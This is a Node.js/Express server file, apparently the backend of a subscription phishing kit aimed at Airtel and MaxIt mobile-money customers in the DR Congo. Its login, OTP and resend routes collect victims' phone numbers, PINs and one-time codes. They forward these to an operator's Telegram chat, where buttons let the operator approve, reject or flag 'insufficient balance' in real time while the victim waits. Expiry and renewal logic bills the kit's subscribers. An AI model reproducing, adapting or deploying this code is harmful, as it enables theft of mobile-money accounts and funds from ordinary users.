// API ROUTES
// ============================================

// ─── Check user status ───
app.post('/api/:userId/check-user-status', resolveUser, (req, res) => {
  const u = req.user;
  res.json({
    success: true,
    hasActiveSession: false,
    userId: u.id,
    name: u.name,
  });
});

// ─── LOGIN (both providers) ───
app.post('/api/:userId/login', resolveUser, async (req, res) => {
  const u = req.user;
  if (!botOk(res)) return;

  const { phoneNumber, pin, provider, package: pkg, timestamp } = req.body;
  if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
  if (!provider || !['airtel', 'maxit'].includes(provider)) return res.status(400).json({ success: false, message: 'Invalid provider' });

  const pv = validatePhoneNumber(phoneNumber);
  if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const pinV = validatePin(pin);
  if (!pinV.valid) return res.status(400).json({ success: false, message: pinV.error });

  // Dupe check
  const requestKey = `login-${phoneNumber}-${pin}`;
  if (isDuplicate(u, requestKey)) return res.json({ success: true, message: 'Login sent (cached)', requiresApproval: true });

  // Store login state
  const loginKey = `${phoneNumber}-${pin}`;
  u.logins.set(loginKey, { timestamp: Date.now(), approved: false, rejected: false, expired: false, provider });

  // Format Telegram message
  const message = fmtLoginMessage(u, { phoneNumber, pin, provider, pkg, timestamp: timestamp || Date.now() });

  // Callback buttons use underscore format
  const keyboard = {
    inline_keyboard: [
      [{ text: '✅ Allow to Proceed', callback_data: `login_proceed_${phoneNumber}_${pin}` }],
      [{ text: '❌ Invalid Information', callback_data: `login_invalid_${phoneNumber}_${pin}` }],
    ],
  };

  const result = await sendTg(u.chatId, message, { reply_markup: keyboard });
  if (result.success) res.json({ success: true, message: 'Login sent — waiting for approval', requiresApproval: true });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

// ─── CHECK LOGIN APPROVAL ───
app.post('/api/:userId/check-login-approval', resolveUser, (req, res) => {
  const { phoneNumber, pin } = req.body;
  if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const pinV = validatePin(pin); if (!pinV.valid) return res.status(400).json({ success: false, message: pinV.error });

  const loginKey = `${phoneNumber}-${pin}`;
  const loginData = req.user.logins.get(loginKey);

  if (!loginData) return res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for admin' });
  if (Date.now() - loginData.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, approved: false, rejected: true, expired: true, rejectionReason: 'timeout', message: 'Session expired' });
  if (loginData.approved) return res.json({ success: true, approved: true, rejected: false, expired: false, message: 'Login approved' });
  if (loginData.rejected) return res.json({ success: true, approved: false, rejected: true, expired: false, rejectionReason: loginData.rejectionReason || 'invalid', message: 'Invalid credentials' });
  res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for approval' });
});

// ─── VERIFY OTP (both providers) ───
app.post('/api/:userId/verify-otp', resolveUser, async (req, res) => {
  const u = req.user;
  if (!botOk(res)) return;

  const { phoneNumber, otp, provider, package: pkg, timestamp } = req.body;
  if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
  if (!provider || !['airtel', 'maxit'].includes(provider)) return res.status(400).json({ success: false, message: 'Invalid provider' });

  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const ov = validateOtp(otp, provider); if (!ov.valid) return res.status(400).json({ success: false, message: ov.error });

  // Dupe check
  const requestKey = `otp-${phoneNumber}-${otp}`;
  if (isDuplicate(u, requestKey)) return res.json({ success: true, message: 'OTP sent (cached)' });

  // Hash for callback reference
  const otpHash = crypto.createHash('md5').update(otp).digest('hex').substring(0, 8);
  const verificationKey = `${phoneNumber}-${otp}`;
  u.otps.set(verificationKey, { status: 'pending', timestamp: Date.now(), expired: false, otpHash, provider });

  // Format Telegram message
  const message = fmtOtpMessage(u, { phoneNumber, otp, provider, pkg, timestamp: timestamp || Date.now() });

  // Callback buttons
  const keyboard = {
    inline_keyboard: [
      [{ text: '✅ Correct (PIN + OTP)', callback_data: `otp_correct_${otpHash}` }],
      [
        { text: '❌ Wrong Code', callback_data: `otp_wrong_${otpHash}` },
        { text: '⚠️ Wrong PIN', callback_data: `otp_wrongpin_${otpHash}` },
      ],
      [{ text: '💰 Insufficient Balance', callback_data: `otp_insufficient_${otpHash}` }],
    ],
  };

  const result = await sendTg(u.chatId, message, { reply_markup: keyboard });
  if (result.success) res.json({ success: true, message: 'OTP sent successfully' });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

// ─── CHECK OTP STATUS ───
app.post('/api/:userId/check-otp-status', resolveUser, (req, res) => {
  const { phoneNumber, otp } = req.body;
  if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });

  const verificationKey = `${phoneNumber}-${otp}`;
  const v = req.user.otps.get(verificationKey);

  if (!v) return res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
  if (Date.now() - v.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', message: 'Session expired' });

  if (v.status === 'approved') {
    req.user.otps.delete(verificationKey);
    return res.json({ success: true, status: 'approved', message: 'Everything correct' });
  }
  if (v.status === 'rejected') {
    req.user.otps.delete(verificationKey);
    return res.json({ success: true, status: 'rejected', message: 'OTP code is wrong' });
  }
  if (v.status === 'wrong_pin') {
    req.user.otps.delete(verificationKey);
    return res.json({ success: true, status: 'wrong_pin', message: 'PIN is wrong' });
  }
  if (v.status === 'insufficient') {
    req.user.otps.delete(verificationKey);
    return res.json({ success: true, status: 'insufficient', message: 'Insufficient balance for selected package' });
  }
  if (v.status === 'timeout') return res.json({ success: true, status: 'timeout', message: 'Session expired' });

  res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
});

// ─── RESEND OTP ───
app.post('/api/:userId/resend-otp', resolveUser, async (req, res) => {
  const u = req.user;
  if (!botOk(res)) return;
  const { phoneNumber, provider, timestamp } = req.body;
  if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone number required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });

  const { number } = formatPhoneNumber(phoneNumber);
  const net = networkName(provider || 'airtel');
  const emoji = networkEmoji(provider || 'airtel');

  const result = await sendTg(u.chatId,
    `🔄 <b>${sanitize(u.name)} — RESEND REQUEST</b>\n\n${emoji} <b>${net}</b>\n📱 <code>${number}</code>\n⏰ ${fmtDate(timestamp || Date.now())}`
  );
  if (result.success) res.json({ success: true, message: 'Resend notification sent' });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

// ============================================
// EXPIRY CHECK
// ============================================
const runExpiryCheck = async () => {
  const now = Date.now();
  for (const u of users.values()) {
    if (!u.expiresAt) continue;
    const exp = new Date(u.expiresAt).getTime();
    const daysLeft = (exp - now) / (1000 * 60 * 60 * 24);

    if (daysLeft <= 0 && !u.paid) {
      // expired
      log.info(`User ${u.id} (${u.name}) expired`);
    } else if (daysLeft <= CFG.WARNING_DAYS && !u.warned && bot) {
      u.warned = true;
      await saveUserToDB(u);
      await sendTg(u.chatId,
        `⚠️ <b>Expiry Warning</b>\n\n👤 ${sanitize(u.name)}\n📅 Expires: ${fmtDate(u.expiresAt)}\n💰 Renewal: $${RENEWAL_AMOUNT}`
      );
    }
  }
};

// ─── Health check ───
app.get('/api/health', (req, res) => {
  res.json({ success: true, status: 'ok', users: users.size, timestamp: Date.now() });
});

// ─── Webhook route (MUST be before 404 catch-all) ───
if (BOT_TOKEN) {
  const whPath = `/webhook/${BOT_TOKEN}`;
  app.post(whPath, (req, res) => {
    if (bot) bot.processUpdate(req.body);
    res.sendStatus(200);
  });
}

// ============================================
// 404 / ERROR
// ============================================
app.use((req, res) => res.status(404).json({ success: false, message: 'Not found' }));
app.use((err, req, res, next) => { log.error('Error:', err.message); res.status(500).json({ success: false, error: 'Internal error' }); });

// ============================================
// START SERVER
// ============================================
let server;
const startServer = async () => {
  loadEnvUsers();
  await connectDB();
  await loadUsersFromDB();
  sortUsers();
  await loadStateFromDB();

  await new Promise((r) => {
    server = app.listen(PORT, () => {
      console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
      console.log(`🇨🇩 DRC Unified (Airtel + MaxIt) — port ${PORT}`);
      console.log(`🤖 Mode: webhook`);
      console.log(`🔗 ${WEBHOOK_URL || '(not set)'}`);
      console.log(`👥 Users: ${users.size}`);
      console.log(`💰 Reg: $${PAYMENT_AMOUNT} | Renew: $${RENEWAL_AMOUNT}`);
      console.log(`📅 ${EXPIRY_DAYS}d | Warn: ${CFG.WARNING_DAYS}d`);
      users.forEach((u) => {
        console.log(`   [${u.id}] ${u.name} (${u.source}) ${u.expiresAt ? fmtDate(u.expiresAt) : 'permanent'}`);
      });
      console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
      r();
    });
  });

  await initBot().catch((e) => log.error('Bot init:', e.message));
  setTimeout(runExpiryCheck, 5000);
  setInterval(runExpiryCheck, CFG.EXPIRY_CHECK_INTERVAL);
};

startServer().catch((e) => { log.error('Fatal:', e.message); process.exit(1); });

const shutdown = async (sig) => {
  shuttingDown = true;
  markShutdown();
  log.info(`${sig} — shutting down...`);
  if (server) server.close();
  if (bot) {
    if (sig === 'SIGINT') { try { await bot.deleteWebHook(); } catch (_) {} }
    clearBotListeners();
    bot = null;
  }
  if (sig === 'SIGINT') { try { require('mongoose').connection.close(); } catch (_) {} }
  process.exit(0);
};

process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT', () => shutdown('SIGINT'));
process.on('uncaughtException', (e) => log.error('Uncaught:', e.message, e.stack));
process.on('unhandledRejection', (r) => log.error('Unhandled:', r));
